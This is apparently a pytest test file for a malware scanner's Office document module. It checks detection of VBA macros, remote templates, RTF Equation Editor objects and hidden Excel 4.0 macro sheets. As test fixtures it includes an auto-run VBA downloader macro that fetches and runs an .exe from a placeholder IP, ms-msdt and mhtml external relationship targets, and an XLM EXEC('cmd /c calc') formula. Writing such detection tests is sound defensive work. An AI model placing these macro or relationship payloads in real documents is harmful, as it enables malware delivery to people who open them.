"""Office documents: VBA macros, remote templates, RTF exploit objects. Generated harmless samples."""
import pytest

from zscan import documents
from zscan.scanner import Scanner
from zscan.yara_engine import YaraEngine

from samples import (EICAR, build_cfb, build_doc_with_macros, build_ooxml, build_vba_project, ovba_compress,
                     rels, vba_source)


@pytest.fixture(scope="module")
def scanner():
    s = Scanner(YaraEngine(community=False))
    s.own_hashes = frozenset()
    return s


def scan(scanner, tmp_path, name, data):
    p = tmp_path / name
    p.write_bytes(data)
    return scanner.scan_file(p)


def titles(rep):
    return [f.title for f in rep.findings]


# MS-OVBA 3.2 worked example: copy tokens of growing bit widths.
SPEC_IN = bytes.fromhex("012FB000236161616263646582660070616768696A01380861"
                        "6B6C00306D6E6F70067102700410727374757610777879"
                        "7A003C")
SPEC_OUT = b"#aaabcdefaaaaghijaaaaaklaaamnopqaaaaaaaaaaaarstuvwxyzaaa"


def test_decompress_spec_example_and_round_trip():
    assert documents.decompress(SPEC_IN) == SPEC_OUT
    data = bytes(range(256)) * 40
    assert documents.decompress(ovba_compress(data)) == data


@pytest.mark.parametrize("bad", [b"", b"\x02abc", b"\x01\x00\x00", b"\x01\xff\xbf\x01\xff\xff"])
def test_decompress_refuses_garbage(bad):
    with pytest.raises(documents.CompressionError):
        documents.decompress(bad)


def test_decompress_size_limit():
    with pytest.raises(documents.CompressionError):
        documents.decompress(ovba_compress(b"a" * 10000), limit=5000)


DROPPER = ('Sub AutoOpen()\r\n'
           '  Set x = CreateObject("MSXML2.XMLHTTP")\r\n'
           '  x.Open "GET", "http://203.0.113.9/a.exe", False\r\n'
           '  Shell Environ("TEMP") & "\\a.exe"\r\n'
           'End Sub\r\n')


def test_auto_run_downloader_macro_is_flagged(scanner, tmp_path):
    doc = build_doc_with_macros({"NewMacros": vba_source(DROPPER, "NewMacros")})
    rep = scan(scanner, tmp_path, "invoice.doc", doc)
    assert rep.verdict == "suspicious" or rep.verdict == "malicious"
    found = [f for f in rep.findings if f.source == "macro" and f.severity == 4]
    assert found and "downloads" in found[0].title and "starts programs" in found[0].title
    assert any(c.path.endswith("!Macros/VBA/NewMacros") for c in rep.children)


def test_macro_source_goes_through_yara(scanner, tmp_path):
    doc = build_doc_with_macros({"Module1": vba_source("' " + EICAR.decode() + "\r\n")})
    rep = scan(scanner, tmp_path, "test.doc", doc)
    assert rep.verdict == "malicious"
    assert any("EICAR" in t for c in rep.children for t in titles(c))


def test_harmless_macro_is_clean(scanner, tmp_path):
    doc = build_doc_with_macros({"Module1": vba_source("Sub FormatTable()\r\n  Selection.Font.Bold = True\r\nEnd Sub\r\n")})
    rep = scan(scanner, tmp_path, "report.doc", doc)
    assert rep.verdict == "clean"
    assert "Document contains VBA macros" in titles(rep)


def test_macros_found_without_a_dir_stream(scanner, tmp_path):
    doc = build_doc_with_macros({"Module1": vba_source(DROPPER)}, with_dir=False)
    rep = scan(scanner, tmp_path, "nodir.doc", doc)
    assert any(f.source == "macro" and f.severity == 4 for f in rep.findings)


def test_docm_vba_project_inside_the_zip(scanner, tmp_path):
    vba_bin = build_cfb(build_vba_project({"ThisDocument": vba_source(DROPPER, "ThisDocument")}))
    docm = build_ooxml({"word/document.xml": b"<w:document/>", "word/vbaProject.bin": vba_bin})
    rep = scan(scanner, tmp_path, "letter.docm", docm)
    assert rep.verdict != "clean"
    assert any(n.path.endswith("vbaProject.bin!VBA/ThisDocument") for n in rep.iter_tree())


def test_damaged_ole_is_noted_not_crashed(scanner, tmp_path):
    rep = scan(scanner, tmp_path, "broken.doc", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\xff" * 600)
    assert rep.verdict in ("clean", "suspicious")
    assert any("OLE structure unreadable" in u for u in rep.unscanned)


@pytest.mark.parametrize("typ,target,sev", [
    ("attachedTemplate", "https://203.0.113.7/t.dotm", 4),
    ("oleObject", "http://example.invalid/x.html!", 5),
    ("oleObject", "mhtml:http://example.invalid/x.html!x-usc:http://example.invalid/", 5),
    ("hyperlink", "ms-msdt:/id PCWDiagnostic", 5),
])
def test_ooxml_external_relationships(scanner, tmp_path, typ, target, sev):
    docx = build_ooxml({"word/document.xml": b"<w:document/>",
                        "word/_rels/settings.xml.rels": rels((typ, target, True))})
    rep = scan(scanner, tmp_path, "cv.docx", docx)
    assert max(f.severity for f in rep.findings if f.source == "document") == sev


def test_ordinary_external_links_are_fine(scanner, tmp_path):
    docx = build_ooxml({"word/document.xml": b"<w:document/>",
                        "word/_rels/document.xml.rels": rels(("hyperlink", "https://example.com/", True),
                                                             ("styles", "styles.xml", False))})
    rep = scan(scanner, tmp_path, "plain.docx", docx)
    assert not [f for f in rep.findings if f.source == "document"]
    assert rep.verdict == "clean"


def test_rtf_equation_editor_and_objupdate(scanner, tmp_path):
    rtf = (b"{\\rtf1\\ansi{\\object\\objemb\\objupdate{\\*\\objclass Equation.3}{\\*\\objdata 0105000002000000"
           b"0b000000\n4571756174\n696f6e2e3300}}}")
    rep = scan(scanner, tmp_path, "order.rtf", rtf)
    assert rep.file_type == "rtf"
    assert "RTF with an Equation Editor object" in titles(rep)
    assert "RTF object set to update itself on opening" in titles(rep)
    assert rep.verdict != "clean"
    plain = scan(scanner, tmp_path, "letter.rtf", b"{\\rtf1\\ansi Dear reader,\\par}")
    assert plain.verdict == "clean"


def test_module_offsets_handles_project_version_quirk():
    import struct
    body = (struct.pack("<HIIH", 0x0009, 4, 1, 2) + struct.pack("<HI", 0x001A, 2) + b"M1"
            + struct.pack("<HI", 0x0031, 4) + struct.pack("<I", 77) + struct.pack("<HI", 0x0010, 0))
    assert documents.module_offsets(body) == {"M1": 77}


# ---------------------------------------------------------------- Excel 4.0 macros

def test_xls_very_hidden_auto_open_xlm(scanner, tmp_path):
    from samples import build_xls
    xls = build_xls([("Sheet1", 0, 0), ("Macro1", 2, 1)], auto_open=True,
                    formulas=b"\x17\x12\x00URLDownloadToFileA(")
    rep = scan(scanner, tmp_path, "invoice.xls", xls)
    t = titles(rep)
    assert "Workbook contains Excel 4.0 (XLM) macro sheets" in t
    assert "Excel 4.0 macro sheet is hidden" in t
    assert "Excel 4.0 macros run when the workbook opens (Auto_Open)" in t
    assert rep.verdict != "clean"


def test_xls_without_macro_sheets_is_quiet(scanner, tmp_path):
    from samples import build_xls
    rep = scan(scanner, tmp_path, "budget.xls", build_xls([("Sheet1", 0, 0), ("Old", 1, 0)]))
    assert not [f for f in rep.findings if f.source == "macro"] and rep.verdict == "clean"


def test_xlsm_macro_sheet(scanner, tmp_path):
    wb = (b'<workbook xmlns:r="r"><sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/>'
          b'<sheet name="Nothing" sheetId="2" state="veryHidden" r:id="rId2"/></sheets>'
          b'<definedNames><definedName name="_xlnm.Auto_Open">Nothing!$A$1</definedName></definedNames></workbook>')
    rels = (b'<Relationships><Relationship Id="rId1" Type="http://x/worksheet" Target="worksheets/sheet1.xml"/>'
            b'<Relationship Id="rId2" Type="http://schemas.microsoft.com/office/2006/relationships/xlMacrosheet" '
            b'Target="macrosheets/sheet1.xml"/></Relationships>')
    sheet = b'<xm:macrosheet><c><f>EXEC("cmd /c calc")</f></c><c><f>HALT()</f></c></xm:macrosheet>'
    xlsm = build_ooxml({"xl/workbook.xml": wb, "xl/_rels/workbook.xml.rels": rels,
                        "xl/worksheets/sheet1.xml": b"<worksheet/>", "xl/macrosheets/sheet1.xml": sheet})
    rep = scan(scanner, tmp_path, "report.xlsm", xlsm)
    found = {f.title: f.detail for f in rep.findings if f.source == "macro"}
    assert found["Workbook contains Excel 4.0 (XLM) macro sheets"] == "Nothing (very hidden)"
    assert found["Excel 4.0 macro sheet is hidden"].startswith("Nothing:")
    assert "Excel 4.0 macros run when the workbook opens (Auto_Open)" in found
    assert found["Excel 4.0 macros call programs, DLLs or downloads"] == "EXEC"
    plain = build_ooxml({"xl/workbook.xml": b"<workbook/>", "xl/worksheets/sheet1.xml": b"<worksheet/>"})
    assert not [f for f in scan(scanner, tmp_path, "plain.xlsx", plain).findings if f.source == "macro"]
